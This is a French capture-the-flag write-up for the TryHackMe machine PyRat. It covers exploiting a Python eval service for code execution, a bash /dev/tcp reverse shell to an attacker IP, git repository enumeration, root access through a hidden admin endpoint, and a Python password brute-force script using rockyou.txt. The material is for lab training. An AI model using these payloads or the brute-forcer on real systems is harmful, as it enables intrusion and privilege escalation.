# PyRat — Writeup

## Contexte

Machine TryHackMe avec un service Python sur le port 8000 qui évalue des expressions Python. Objectif : récupérer le flag user (`think`) puis le flag root.

## 1. Reconnaissance du service

Connexion au service :

```
nc $TARGET 8000
```

Le service évalue ce qu'on lui envoie. Tester `ls` renvoie :

```
name 'ls' is not defined
```

Ce n'est donc pas un shell, mais un `eval()` Python. La valeur de retour n'est pas affichée automatiquement : il faut utiliser `print()`.

Test de confirmation :

```
print(1+1)
```

Réponse : `2`. Le service exécute bien du Python avec affichage via `print`.

## 2. Exécution de commandes

```
print(__import__('os').popen('id').read())
```

Réponse :

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

On a une exécution de commandes en tant que `www-data`.

## 3. Reverse shell

Sur la machine attaquante, récupérer l'IP tun0 :

```
ip a show tun0
```

Lancer un listener :

```
rlwrap nc -lvnp 4444
```

Envoyer le payload :

```
print(__import__('os').popen('bash -c "bash -i >& /dev/tcp/192.168.130.110/4444 0>&1"').read())
```

On obtient un shell `www-data`.

## 4. Énumération basique

```
id
pwd
ls /home
ls -la /var/mail
cat /var/mail/think
```

Le mail de `think` révèle qu'un RAT a été installé et mentionne un dépôt GitHub. Cela oriente vers un dépôt git sur la machine.

## 5. Découverte du dépôt git

```
find / -name ".git" -type d 2>/dev/null
```

Résultat : `/opt/dev/.git`, appartenant à `think`.

Le dépôt est protégé par la vérification `dubious ownership` de git. Contournement :

```
cd /tmp
export HOME=/tmp
git config --global --add safe.directory /opt/dev
git --git-dir=/opt/dev/.git log --oneline --all
git --git-dir=/opt/dev/.git log -p --all
```

On récupère `pyrat.py.old` :

```python
def switch_case(client_socket, data):
    if data == 'some_endpoint':
        get_this_enpoint(client_socket)
    else:
        uid = os.getuid()
        if (uid == 0):
            change_uid()
        if data == 'shell':
            shell(client_socket)
        else:
            exec_python(client_socket, data)
```

Deux informations :

- un endpoint `some_endpoint` existe avant le drop de privilèges ;
- un endpoint `shell` existe après le drop.

## 6. Vérification du processus actif

```
ps aux | grep pyrat
```

Résultat notable :

```
root       729  /bin/sh -c python3 /root/pyrat.py 2>/dev/null
root       730  python3 /root/pyrat.py
```

Le service tourne en root depuis `/root/pyrat.py`. Le fichier n'est pas lisible par `think`, mais le processus est lancé en root.

Tester `some_endpoint` sur la version live :

```
nc $TARGET 8000
some_endpoint
```

Réponse :

```
name 'some_endpoint' is not defined
```

La branche backdoor a été retirée dans la version active. `some_endpoint` est un leurre sur cette instance.

## 7. Compréhension de la logique

Le code actif expose donc :

- `shell` : exécute `/bin/sh` après le `change_uid()`, donc en `www-data` ;
- `admin` : endpoint caché, protégé par mot de passe, qui permet d'accéder à `shell` en tant que root ;
- toute autre chaîne : évaluée comme expression Python après le drop en `www-data`.

L'exploitation passe par `admin`.

## 8. Exploitation de l'endpoint admin

Se connecter au service :

```
nc $TARGET 8000
```

Envoyer :

```
admin
```

Le service répond :

```
Password:
```

Tester un mot de passe courant (par exemple `abc123`). En cas de succès :

```
Welcome Admin!!! Type "shell" to begin
```

Envoyer :

```
shell
```

On obtient un shell root.

## 9. Fuzzing du mot de passe (si nécessaire)

Si le mot de passe n'est pas trivial, automatiser depuis la machine cible avec `rockyou.txt`.

Script Python sur la cible (`/tmp/fuzz.py`) :

```python
import socket

host = "127.0.0.1"
port = 8000

with open("/usr/share/wordlists/rockyou.txt", "r", errors="ignore") as f:
    for pwd in f:
        pwd = pwd.strip()
        try:
            s = socket.socket()
            s.settimeout(3)
            s.connect((host, port))
            s.sendall(b"admin\r\n")
            s.recv(1024)
            s.sendall((pwd + "\r\n").encode())
            resp = s.recv(1024).decode(errors="ignore")
            s.close()
            if "Password:" not in resp:
                print("[+] PASSWORD FOUND:", pwd)
                print(resp)
                break
        except Exception:
            pass
```

Exécution :

```
python3 /tmp/fuzz.py
```

## 10. Récupération des flags

Une fois root :

```
id
cat /root/root.txt
cat /home/think/user.txt
```

## 11. Synthèse des points clés

- Le service évalue du Python ; toujours encapsuler dans `print(...)` pour obtenir un retour.
- Le code source du service n'est pas lisible directement, mais `pyrat.py.old` dans le dépôt git en révèle la structure.
- Le processus `pyrat.py` tourne en root ; les endpoints sont ordonnés : backdoor avant drop, `shell` après drop, `admin` pour remonter en root.
- `some_endpoint` est neutralisé sur la version live, il faut utiliser `admin` + mot de passe.
- Une fois `shell` obtenu via `admin`, le contexte est root et le flag `/root/root.txt` est directement lisible.
